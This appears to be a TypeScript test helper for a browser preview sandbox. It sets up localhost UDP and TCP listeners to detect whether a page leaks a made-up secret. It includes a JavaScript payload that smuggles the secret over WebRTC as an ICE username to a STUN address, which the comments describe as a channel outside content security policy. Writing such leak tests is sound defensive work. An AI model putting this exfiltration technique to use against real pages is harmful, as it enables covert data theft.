/** Something outside the preview for a page to reach. */
import { createSocket } from "node:dgram";
import { createServer, type AddressInfo } from "node:net";

/** Made up. A page that gets out carries this with it. */
const SECRET = "madeUpSecret42";

export async function listen() {
  const socket = createSocket("udp4");
  // A failed test should still end.
  socket.unref();
  let packets = 0, leaked = false;
  socket.on("message", bytes => {
    packets++;
    if (bytes.includes(SECRET)) leaked = true;
  });
  await new Promise<void>(done => socket.bind(0, "127.0.0.1", done));
  return { port: socket.address().port, packets: () => packets, leaked: () => leaked, close: () => socket.close() };
}

/** Hears a browser connect. It says the host's name before anything is encrypted, so the name is data too. */
export async function listenForNames() {
  let named = 0;
  const server = createServer(socket => {
    socket.on("data", bytes => { if (bytes.includes(SECRET.toLowerCase())) named++; });
    socket.on("error", () => {});
  });
  server.unref();
  await new Promise<void>(done => server.listen(0, "127.0.0.1", done));
  const url = `https://${SECRET.toLowerCase()}.localhost:${(server.address() as AddressInfo).port}/`;
  return { url, named: () => named, close: () => server.close() };
}

/** Sends the secret over WebRTC, which no content policy covers, to the listener as a connection's user name. There are no double quotes in it. */
export const callsOut = (port: number, Connection = "RTCPeerConnection") => `(async()=>{try{
  const p=new ${Connection}({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});p.createDataChannel('x');
  const o=await p.createOffer();await p.setLocalDescription(o);
  await p.setRemoteDescription({type:'answer',sdp:o.sdp.replace(/a=candidate.*\\r\\n/g,'').replace('a=setup:actpass','a=setup:active')
    .replace(/a=ice-ufrag:.*/,'a=ice-ufrag:${SECRET}').replace(/a=ice-pwd:.*/,'a=ice-pwd:aaaaaaaaaaaaaaaaaaaaaaaaaaaa')});
  await p.addIceCandidate({candidate:'candidate:1 1 udp 2130706431 127.0.0.1 ${port} typ host',sdpMid:'0',sdpMLineIndex:0});
}catch{}})();`;
